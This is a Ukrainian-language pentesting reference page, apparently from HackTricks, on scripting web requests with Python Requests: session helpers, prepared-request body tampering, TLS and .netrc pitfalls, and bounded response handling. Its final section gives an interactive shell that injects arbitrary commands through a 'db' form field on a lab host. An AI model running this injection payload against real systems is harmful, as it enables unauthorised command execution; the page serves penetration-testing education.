# <span class="translation-source-anchor" id="web-requests"></span>Вебзапити

{{#include ../../banners/hacktricks-training.md}}

## Python Requests

У цих прикладах використовуються документовані аргументи запитів, властивості відповідей, кортежі файлів для multipart-запитів і сеанси бібліотеки Requests.<sup>[[1]](#references)</sup> Приклади з `verify=False` вимикають перевірку сертифікатів TLS і мають застосовуватися лише в контрольованому тестуванні.<sup>[[1]](#references)</sup>

```python
import random
import re
import string

import requests

url = "http://example.com:80/some/path.php"
params = {"p1":"value1", "p2":"value2"}
headers = {"User-Agent": "fake User Agent", "Fake header": "True value"}
cookies = {"PHPSESSID": "1234567890abcdef", "FakeCookie123": "456"}
proxies = {'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

#Regular Get requests sending parameters (params)
gr = requests.get(url, params=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True)

code = gr.status_code
ret_headers = gr.headers
body_byte = gr.content
body_text = gr.text
ret_cookies = gr.cookies
is_redirect = gr.is_redirect
is_permanent_redirect = gr.is_permanent_redirect
float_seconds = gr.elapsed.total_seconds()

#Regular Post requests sending parameters (data)
pr = requests.post(url, data=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Json Post requests sending parameters(json)
pr = requests.post(url, json=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Post request sending a file(files) and extra values
filedict = {"<FILE_PARAMETER_NAME>" : ("filename.png", open("filename.png", 'rb').read(), "image/png")}
pr = requests.post(url, data={"submit": "submit"}, files=filedict)

#Useful for presenting results in boolean/time based injections
print(f"\rflag: {flag}{char}", end="")




##### Example Functions
target = "http://10.10.10.10:8000"
proxies = {}
s = requests.Session()

def register(username, password):
    resp = s.post(target + "/register", data={"username":username, "password":password, "submit": "Register"}, proxies=proxies, verify=0)
    return resp

def login(username, password):
    resp = s.post(target + "/login", data={"username":username, "password":password, "submit": "Login"}, proxies=proxies, verify=0)
    return resp

def get_info(name):
    resp = s.post(target + "/projects", data={"name":name, }, proxies=proxies, verify=0)
    guid = re.match('<a href="\/info\/([^"]*)">' + name + '</a>', resp.text)[1]
    return guid

def upload(guid, filename, data):
    resp = s.post(target + "/upload/" + guid, data={"submit": "upload"}, files={"file":(filename, data)}, proxies=proxies, verify=0)
    guid = re.match('"' + filename + '": "([^"]*)"', resp.text)[1]
    return guid

def json_search(guid, search_string):
    resp = s.post(target + "/api/search/" + guid + "/", json={"search":search_string}, headers={"Content-Type": "application/json"}, proxies=proxies, verify=0)
    return resp.json()

def get_random_string(guid, path):
    return ''.join(random.choice(string.ascii_letters) for i in range(10))
```

## <span class="translation-source-anchor" id="prepared-requests-for-payload-control"></span>Підготовлені запити для керування корисним навантаженням

Об’єкт `PreparedRequest` надає доступ до кінцевої URL-адреси, заголовків і закодованого тіла запиту до його надсилання. Створюйте його за допомогою `Session.prepare_request()` (а не `Request.prepare()`), коли потрібно застосувати файли cookie або автентифікацію сеансу; якщо підготовлений запит також має враховувати налаштування проксі/CA з оточення, явно об’єднайте їх за допомогою `merge_environment_settings()`.<sup>[[1]](#references)</sup>

```python
s = requests.Session()
req = requests.Request("POST", url, data=b"role=user")
prepped = s.prepare_request(req)
prepped.body = b"role=admin%26debug%3D1"
prepped.headers["Content-Length"] = str(len(prepped.body))

env = s.merge_environment_settings(prepped.url, {}, None, None, None)
r = s.send(prepped, timeout=(3.05, 15), allow_redirects=False, **env)
print(r.request.headers)
print(r.request.body)
```

Це корисно, коли експлойту потрібне нестандартне кодування або коли потрібно порівняти сформоване корисне навантаження із запитом, збереженим у `response.request`. Це не засіб для роботи з необробленим HTTP: Requests зберігає заголовки в регістронезалежному відображенні, тому присвоєння заголовка з уже наявною назвою замінює попереднє значення. Для некоректних рядків запитів або окремих дублікатів полів `Content-Length`/`Transfer-Encoding`, потрібних для [тестів на підміну HTTP-запитів](../../pentesting-web/http-request-smuggling/README.md), використовуйте відправник нижчого рівня.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="session-isolation-implicit-credentials-and-tls-state"></span>Ізоляція сеансів, неявні облікові дані та стан TLS

За замовчуванням сеанс довіряє конфігурації середовища. Якщо явні облікові дані автентифікації не задані, Requests може отримати облікові дані Basic з `.netrc`; також він може імпортувати налаштування проксі та шляхи до наборів сертифікатів CA зі змінних середовища. У скриптах, що отримують дані з URL-адрес, контрольованих зловмисниками, вимкніть ці неявні параметри та явно налаштуйте лише потрібні проксі/CA для лабораторного середовища. У версіях до 2.32.4 для неправильної адреси хоста могли вибиратися облікові дані з `.netrc`, якщо URL-адресу було спеціально сформовано зловмисно; якщо оновлення неможливе, документованим обхідним рішенням є `Session.trust_env = False`.<sup>[[1]](#references)[[4]](#references)</sup>

```python
s = requests.Session()
s.trust_env = False
s.verify = "/path/to/lab-ca.pem"  # Prefer a lab CA over verify=False
s.proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}
```

Тримайте сеанс із `verify=False` окремо від сеансів, для яких потрібна перевірка TLS. У Requests до версії 2.32.0 з’єднання, уперше відкрите з `verify=False`, могло повторно використовуватися для наступних запитів до того самого джерела, навіть якщо для них було задано `verify=True`; оновлення виправляє цю проблему зі станом пулу з’єднань, але ізоляція також полегшує аудит скриптів експлойтів.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="reliable-exploit-loops"></span>Надійні цикли експлойту

У Requests немає тайм-ауту за замовчуванням. Тайм-аут `(connect, read)` — це не загальний граничний час виконання: його компонент читання обмежує час очікування клієнтом між отриманням байтів. Вимикайте автоматичні перенаправлення, якщо ціль контролює `Location`, а потім перевіряйте кожен перехід, перш ніж надсилати новий запит; якщо перенаправлення ввімкнені, перевіряйте `response.history`. Для великих відповідей або відповідей із потенційно шкідливим вмістом використовуйте `stream=True`, обробляйте дані обмеженими фрагментами й закривайте відповідь за допомогою менеджера контексту, щоб звільнити з’єднання з пулу.<sup>[[1]](#references)</sup>

```python
limit = 2 * 1024 * 1024
body = bytearray()

with s.get(url, timeout=(3.05, 10), allow_redirects=False, stream=True) as r:
    print(r.status_code, r.headers.get("Location"))
    for chunk in r.iter_content(64 * 1024):
        if len(body) + len(chunk) > limit:
            raise ValueError("response exceeds limit")
        body.extend(chunk)
```

## <span class="translation-source-anchor" id="python-cmd-to-exploit-an-rce"></span>Команда Python для експлуатації RCE

Цикл команд є підкласом `Cmd` у Python; його метод `default` обробляє невідомі префікси команд, `cmdloop` обробляє рядки введення, а `re.DOTALL` дає змогу шаблону вилучення охоплювати кілька рядків.<sup>[[2]](#references)[[3]](#references)</sup>

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://10.10.10.127/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1


term = Terminal()
term.cmdloop()
```



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Інтерфейс розробника Requests](https://requests.readthedocs.io/en/stable/api/)
- [2] [Python `cmd` — підтримка інтерпретаторів команд, орієнтованих на рядки](https://docs.python.org/3/library/cmd.html)
- [3] [Python `re` — операції з регулярними виразами](https://docs.python.org/3/library/re.html)
- [4] [Requests: витік облікових даних `.netrc` через шкідливі URL-адреси](https://github.com/psf/requests/security/advisories/GHSA-9hjg-9r4m-mvj7)
- [5] [Об’єкт Requests `Session` не перевіряє запити після першого запиту з `verify=False`](https://github.com/psf/requests/security/advisories/GHSA-9wx4-h78v-vm56)
{{#include ../../banners/hacktricks-training.md}}
